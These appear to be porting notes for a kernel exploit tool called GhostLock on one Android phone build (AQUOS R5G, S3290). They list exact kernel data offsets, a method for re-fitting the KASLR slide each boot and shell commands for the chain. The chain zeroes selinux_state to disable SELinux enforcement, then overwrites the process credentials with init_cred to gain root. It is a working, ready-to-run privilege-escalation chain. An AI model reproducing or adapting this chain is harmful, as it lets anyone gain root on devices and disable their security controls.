# GhostLock adapter notes — SH-51A (AQUOS R5G, build S3290)

Target:

```
Linux version 4.19.125-perf (S3290 / 03.00.06, banagher / SM8250)
```

The `aquos_r5g` target in this tree was written against the S2011 build of the
same kernel. These notes record what was measured on S3290 and what had to be
changed for the chain to run there.

## Offset table

`src/devices/aquos_r5g/target.h` was re-checked against the real image
(`/proc/kallsyms` dumped at runtime, then mapped to image offsets by
subtracting `_head`). Result:

- **`.data` is byte-identical to S2011.** `init_cred 0x27ab4d0`,
  `init_task 0x279bec0`, `init_uts_ns 0x279bc68`, `empty_zero_page 0x2a0f000`,
  `root_task_group 0x2a15d40`, `sysctl_bootid 0x2aa9a4c`,
  `kptr_restrict 0x279b790`, `nfulnl_logger 0x2792270` — all delta 0.
  The chain only touches `.data`, which is why the table transfers as-is.
- **`.text` is shifted by `+0x2bc8`** relative to the S2011 dump, `.rodata` by
  `+0x2d0` / `+0xb40`, and the `ashmem` family by `+11208`. Anything that
  depends on a function offset has to be re-derived; do not reuse the S2011
  values.
- `_etext 0x1580000`, `__end_rodata 0x1fc6000`, `rtic_mp 0x1a80000` matched the
  values predicted from the reconstructed kernel.

The arm64 `Image` in `boot_a` has `text_offset = 0x80000`, so image file offset
equals the symbol offset the table uses.

## KASLR slide is not stable across boots

This is the one thing that breaks the chain silently. The slide differs on
every boot (observed `0x1e74800000`, `0x1f0d000000`, `0x247b000000`). A stale
slide makes `task->cred` resolve to an unrelated address and the write lands in
random memory, which panics.

Re-fit on every boot and check the result:

```sh
S=$(./ghostlock --fit)                      # e.g. 0x247b000000
```

`--fit` was validated by taking `_head` from `/proc/kallsyms` and subtracting
`KIMAGE_TEXT_BASE`; the two agree exactly.

## Chain

```sh
# 1. SELinux -> permissive by zeroing selinux_state (0x31b6000).
#    Skipping this still lands uid 0, but the process ends up in the kernel
#    domain and is denied capability{setuid,setgid} and fd{use}, so it can
#    neither change its uid nor print anything.
KASLR_SLIDE=$S STACK_ZERO_WRITE=1 STACK_TARGET_OFF=0x31b6000 \
  ./ghostlock --stack-probe

# 2. task->cred = init_cred
KASLR_SLIDE=$S ./ghostlock --root-write 'id'
```

Zeroing eight bytes at `selinux_state` covers the `enforcing` field whether it
sits at `+0` or `+1`; this build has `CONFIG_SECURITY_SELINUX_DISABLE` off, so
do not rely on the field offset from a build where it is on.

## Do not use `STACK_CHILD_TARGET` here

The child-node form makes the rb-tree fixup store the parent pointer into the
target as a second effect. On this kernel the extra store hits `cred->usage`
and the following rebalance panics. `STACK_PARENT_WRITE` writes exactly one
value and is what `run_root_write()` now uses.

## Build

```sh
export ANDROID_NDK_HOME=/path/to/android-ndk
cd poc && make          # API=35 by default, override with make API=34
```

Two build fixes were needed and are in this branch: `SRCS` was missing
`src/core/kstack.c`, and the prebuilt toolchain path was hardcoded to
`linux-x86_64`.

## Non-persistent

This is a runtime write into kernel memory. Nothing is written to any
partition, the bootloader stays locked and verified boot is untouched; a reboot
restores SELinux to enforcing and the slide changes, so the chain has to be run
again.
